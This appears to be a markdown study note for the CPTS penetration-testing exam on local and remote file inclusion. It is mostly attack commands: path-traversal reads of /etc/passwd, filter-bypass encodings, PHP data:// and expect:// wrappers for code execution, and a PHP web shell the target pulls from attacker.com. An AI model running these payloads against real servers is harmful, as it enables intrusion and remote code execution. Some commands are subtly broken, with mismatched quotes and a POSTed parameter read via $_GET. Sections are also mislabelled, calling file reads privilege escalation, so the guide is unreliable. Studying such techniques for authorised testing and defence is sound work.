```markdown
---
tags:
  - cpts
  - penetration-testing
  - "File Inclusion"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Local & Remote File Inclusion Techniques

> **🎯 Objective:** Understand and exploit local file inclusion (LFI) and remote file inclusion (RFI) vulnerabilities.

---

## 📋 Overview

This guide covers the basics of LFI, RFI, advanced bypass techniques, PHP wrappers for RCE, automated scanning tools, log poisoning, and defensive measures. It includes HTB Academy labs solutions and manual testing methods.

**Key Concepts:**
- Local File Inclusion (LFI)
- Remote File Inclusion (RFI)
- Path Traversal
- Filter Bypasses
- PHP Wrappers for RCE

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
ffuf -w /opt/useful/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ -u "http://target.com/page.php?file=FUZZ" -mc 200
```

### Service-Specific Enumeration
```bash
curl http://target.com/lfi.php?file=/etc/passwd
curl http://target.com/lfi.php?file=php://filter/convert.base64-encode/resource=index.php
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LFI vulnerability in PHP application | Unauthorized access to system files | High |
| RFI vulnerability allowing remote code execution | Full control over the server | Critical |
| Log poisoning leading to unauthorized access | Compromise of sensitive data | Medium |

### Misconfiguration Checklist
- [ ] Allow URL inclusion is enabled (`allow_url_include=On`)
- [ ] PHP filter functions are not properly sanitized
- [ ] Open-basedir restrictions are too permissive

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Basic LFI Techniques
```bash
curl "http://target.com/lfi.php?file=../../../../etc/passwd"
```

### Attack Vector 2: Advanced Bypasses & PHP Filters
```bash
curl "http://target.com/lfi.php?file=....//....//....//etc/passwd"
curl "http://target.com/lfi.php?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
```

### Attack Vector 3: PHP Wrappers for RCE
```bash
# Data wrapper
curl -X POST --data 'cmd=id' "http://target.com/lfi.php?file=data://text/plain,<?php system($_GET["cmd"]); ?>'
# Expect wrapper
expect -c 'spawn curl http://target.com/lfi.php?file=expect://id; expect eof'
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
curl "http://target.com/lfi.php?file=/proc/self/environ"
curl "http://target.com/lfi.php?file=/var/lib/php/sessions/sess_SESSIONID"
```

### Persistence & Lateral Movement
```bash
echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php
python3 -m http.server 80 &
curl "http://target.com/lfi.php?file=http://attacker.com/shell.php&cmd=id"
```

---

## 🗺️ Exam Mental Model

```text
File Inclusion -> LFI/RFI Vulnerabilities -> Path Traversal/Bypasses -> PHP Wrappers for RCE -> Log Poisoning Techniques -> Automated Scanning Tools -> Defensive Measures
```

> [!SUCCESS] File Inclusion Rule of Thumb
> Always test for path traversal and filter bypass techniques when encountering file inclusion vulnerabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| LFI vulnerability | WAF rules, ModSecurity | Disable `allow_url_include`, restrict open_basedir |
| RFI vulnerability | Network monitoring, IDS/IPS | Disable `allow_url_fopen`, use secure coding practices |
| Log poisoning | Intrusion detection systems | Secure log files, monitor access |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. LFI and RFI vulnerabilities can lead to unauthorized file access and remote code execution.
> 2. Path traversal techniques are commonly used in LFI attacks.
> 3. PHP filters and wrappers can be bypassed using encoding or alternative methods.

---

## 🔗 Related Topics

- [[Web Application Security]]
- [[PHP Vulnerabilities]]
- [[Automated Penetration Testing Tools]]

---

## 🧪 Practice

- [ ] HTB Room: File Inclusion
- [ ] CTF Challenge: LFI/RFI Exploitation
- [ ] Reproduce exploit manually without tools
```